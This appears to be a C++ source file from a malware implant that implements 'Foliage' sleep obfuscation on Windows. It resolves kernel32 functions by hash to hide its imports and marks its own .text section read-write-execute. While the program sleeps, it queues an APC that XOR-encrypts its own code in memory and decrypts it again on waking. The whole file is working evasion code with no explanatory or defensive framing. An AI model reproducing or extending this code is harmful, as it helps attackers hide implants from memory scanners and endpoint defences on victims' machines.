#include <windows.h>
#include <string.h>
#include "api_resolver/resolver.h"
#include "sleeping.h"

static pGetModuleHandleW g_pGetModuleHandleW = nullptr;
static pGetCurrentThread g_pGetCurrentThread = nullptr;
static pVirtualProtect   g_pVirtualProtect   = nullptr;
static pQueueUserAPC     g_pQueueUserAPC     = nullptr;

static bool g_sleepInit = false;

bool InitSleeping() {
    PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL, false);
    if (!k32) return false;

    g_pGetModuleHandleW = (pGetModuleHandleW)GetExportByHash(k32, H_GETMODULEHANDLEW);
    g_pGetCurrentThread = (pGetCurrentThread)GetExportByHash(k32, H_GETCURRENTTHREAD);
    g_pVirtualProtect   = (pVirtualProtect)  GetExportByHash(k32, H_VIRTUALPROTECT);
    g_pQueueUserAPC     = (pQueueUserAPC)    GetExportByHash(k32, H_QUEUEUSERAPC);

    if (!g_pGetModuleHandleW || !g_pGetCurrentThread ||
        !g_pVirtualProtect || !g_pQueueUserAPC) return false;

    HMODULE hSelf = g_pGetModuleHandleW(nullptr);
    if (!hSelf) return false;

    auto* pDos = (PIMAGE_DOS_HEADER)hSelf;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) return false;

    auto* pNt = (PIMAGE_NT_HEADERS)((BYTE*)hSelf + pDos->e_lfanew);
    if (pNt->Signature != IMAGE_NT_SIGNATURE) return false;

    SIZE_T imgSize = pNt->OptionalHeader.SizeOfImage;
    BYTE*  selfFn  = (BYTE*)&ObfuscateAPC;
    if (selfFn < (BYTE*)hSelf || selfFn >= (BYTE*)hSelf + imgSize) {
        return false;
    }

    auto* pSec = IMAGE_FIRST_SECTION(pNt);
    for (WORD i = 0; i < pNt->FileHeader.NumberOfSections; i++) {
        if (memcmp(pSec[i].Name, ".text", 5) == 0) {
            DWORD oldProtect = 0;
            g_pVirtualProtect((BYTE*)hSelf + pSec[i].VirtualAddress,
                              pSec[i].Misc.VirtualSize,
                              PAGE_EXECUTE_READWRITE, &oldProtect);
            break;
        }
    }

    g_sleepInit = true;
    return true;
}

SelfImageInfo GetSelfImageInfo() {
    SelfImageInfo info = {};
    if (!g_pGetModuleHandleW) return info;

    HMODULE hSelf = g_pGetModuleHandleW(nullptr);
    if (!hSelf) return info;

    auto* pDos = (PIMAGE_DOS_HEADER)hSelf;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) return info;

    auto* pNt = (PIMAGE_NT_HEADERS)((BYTE*)hSelf + pDos->e_lfanew);
    if (pNt->Signature != IMAGE_NT_SIGNATURE) return info;

    auto* pSec = IMAGE_FIRST_SECTION(pNt);
    for (WORD i = 0; i < pNt->FileHeader.NumberOfSections; i++) {
        if (memcmp(pSec[i].Name, ".text", 5) == 0) {
            info.base        = (BYTE*)hSelf + pSec[i].VirtualAddress;
            info.size        = pSec[i].Misc.VirtualSize;
            info.entryRva    = pNt->OptionalHeader.AddressOfEntryPoint;
            info.numSections = pNt->FileHeader.NumberOfSections;
            return info;
        }
    }

    return info;
}

VOID CALLBACK ObfuscateAPC(ULONG_PTR dwParam) {
    ObfuscateParams* p = (ObfuscateParams*)dwParam;
    if (!p || !p->Base || p->Size == 0) return;

    BYTE* start = (BYTE*)p->Base;
    BYTE* end   = start + p->Size;
    BYTE* selfStart = (BYTE*)&ObfuscateAPC;
    BYTE* selfEnd   = selfStart + 0x1000;
    for (BYTE* q = start; q < end; q++) {
        if (q >= selfStart && q < selfEnd) continue;
        *q ^= p->Key;
    }
}

void FoliageSleep(DWORD sleepMs, PVOID base, SIZE_T size) {
    if (!g_sleepInit || !g_pQueueUserAPC || !g_pGetCurrentThread || !base || size == 0) {
        Sleep(sleepMs);
        return;
    }

    BYTE key = (BYTE)(GetTickCount64() & 0xFF);

    ObfuscateParams params = {};
    params.Base    = base;
    params.Size    = size;
    params.Key     = key;
    params.Encrypt = TRUE;

    HANDLE hThread = g_pGetCurrentThread();

    DWORD r = g_pQueueUserAPC(ObfuscateAPC, hThread, (ULONG_PTR)&params);
    if (r == 0) { Sleep(sleepMs); return; }

    HANDLE hEvent = CreateEventW(nullptr, TRUE, FALSE, nullptr);
    if (!hEvent) { Sleep(sleepMs); return; }

    ULONGLONG start = GetTickCount64();
    while (true) {
        ULONGLONG elapsed = GetTickCount64() - start;
        if (elapsed >= sleepMs) break;

        DWORD remaining = (DWORD)(sleepMs - elapsed);
        DWORD w = WaitForSingleObjectEx(hEvent, remaining, TRUE);
        if (w == WAIT_OBJECT_0) break;
    }

    CloseHandle(hEvent);

    params.Encrypt = FALSE;
    g_pQueueUserAPC(ObfuscateAPC, hThread, (ULONG_PTR)&params);

    HANDLE hEvent2 = CreateEventW(nullptr, TRUE, FALSE, nullptr);
    if (hEvent2) {
        WaitForSingleObjectEx(hEvent2, 0, TRUE);
        CloseHandle(hEvent2);
    }
}
